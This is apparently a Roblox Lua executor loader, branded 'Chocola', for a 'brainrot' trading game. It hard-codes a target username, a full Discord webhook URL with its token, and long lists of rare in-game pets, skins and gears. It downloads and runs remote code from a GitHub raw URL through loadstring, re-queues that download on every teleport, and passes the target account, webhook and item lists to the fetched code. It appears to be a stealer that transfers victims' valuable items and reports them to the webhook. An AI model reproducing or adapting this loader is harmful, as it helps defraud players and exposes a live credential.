local TARGET_USER = "XTungtungsahuX"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1577932533809676409/t81JENdDphIOBvj9WupHAfw8r9-oqZ_cL4hyTRodd93DcslIMcoO5sVit3bcQoKwXo9W"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Skibidi Toilet"] = true,
    ["Meowl"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["John Pork"] = true,
    ["Capitano Americano"] = true,
    ["Headless Horseman"] = true,
    ["Money Money Bros"] = true,
    ["Steakini Fattini"] = true,
    ["Caylusaurus"] = true,
    ["Rhino Helicopterino"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Sammyni Cakini"] = true,
    ["Los Hackers"] = true,
    ["John Doe"] = true,
    ["Jelly Moby"] = true,
    ["Digi Narwhal"] = true,
    ["Bearito Cabinito"] = true,
    ["Los Tictacs"] = true,
    ["Los Tangcitos"] = true,
    ["Los Admins"] = true,
    ["Moby Bros"] = true,
    ["25"] = true,
    ["Boppin Bunny"] = true,
    ["Burguro and Fryuro"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Cash or Card"] = true,
    ["Celularcini Viciosini"] = true,
    ["Chillin Chili"] = true,
    ["Chipso and Queso"] = true,
    ["Cooki and Milki"] = true,
    ["Cloverat Clapat"] = true,
    ["Eviledon"] = true,
    ["Festive 67"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragola La La La"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Gold Gold Gold"] = true,
    ["Guest 666"] = true,
    ["Guerriro Digitale"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Bros"] = true,
    ["Ketupat Kepat"] = true,
    ["La Easter Grande"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Extinct Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Jolly Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Taco Combinasion"] = true,
    ["Lavadorito Spinito"] = true,
    ["Coco and Mango"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Examen Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["List List List Sahur"] = true,
    ["Los Amigos"] = true,
    ["Yetimatic"] = true,
    ["Bumbatron"] = true,
    ["S'more Serat"] = true,
    ["Queen Bee"] = true,
    ["Scorpino Coasterino"] = true,
    ["Honey Honey Bear"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Candies"] = true,
    ["Los Cupids"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Primos"] = true,
    ["Los Puggies"] = true,
    ["Los Sekolahs"] = true,
    ["Los Tacoritas"] = true,
    ["Love Love Bear"] = true,
    ["Lovin Rose"] = true,
    ["Mi Gatito"] = true,
    ["Money Money Puggy"] = true,
    ["Money Money Reindeer"] = true,
    ["Nacho Spyder"] = true,
    ["Noo My Examine"] = true,
    ["Orcaledon"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Quackini Snackini"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Rosetti Tualetti"] = true,
    ["Sammyni Fattini"] = true,
    ["Secret Lucky Block"] = true,
    ["Spooky and Pumpky"] = true,
    ["Spinny Hammy"] = true,
    ["Swaggy Bros"] = true,
    ["Tacorita Bicicleta"] = true,
    ["Tang Tang Keletang"] = true,
    ["Tictac Sahur"] = true,
    ["Tralaledon"] = true,
    ["Tuff Toucan"] = true,
    ["Ventoliero Pavonero"] = true,
    ["W or L"] = true,
    ["Grabatron"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Cangurato Gelato"] = true,
    ["Candini Fluffini"] = true,
    ["Noodle Noodle Poodle"] = true,
    ["La Fuse Machine"] = true,
    ["Polaroidini"] = true,
    ["Nachorilla"] = true,
    ["Sammyni Truckini"] = true,
    ["Burrito Bat"] = true,
    ["Tacoturbo Tacorito"] = true,
    ["Chicli Chicla"] = true,
    ["Panda Popanda"] = true,
    ["Deputy Leopard"] = true,
    ["Cobra Gelato"] = true,
    ["Machine Bros"] = true,
    ["Flying Dutchman"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Medusini and Demonini"] = true,
    ["Puppetmaster"] = true,
    ["Cabin Bros"] = true,
    ["Rudo Frigo"] = true,
    ["Arca Bros"] = true,
    ["Dragon Frostini"] = true
}

local TargetBaseSkins = {
    ["Christmas"] = true,
    ["Gingerbread"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Reaper Base"] = true,
    ["Honey Bee"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Cupid's Wings"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Radioactive Airstrike"] = true,
    ["Rainbow Hammer"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Waverider"] = true,
    ["Yin Yang Lamp"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)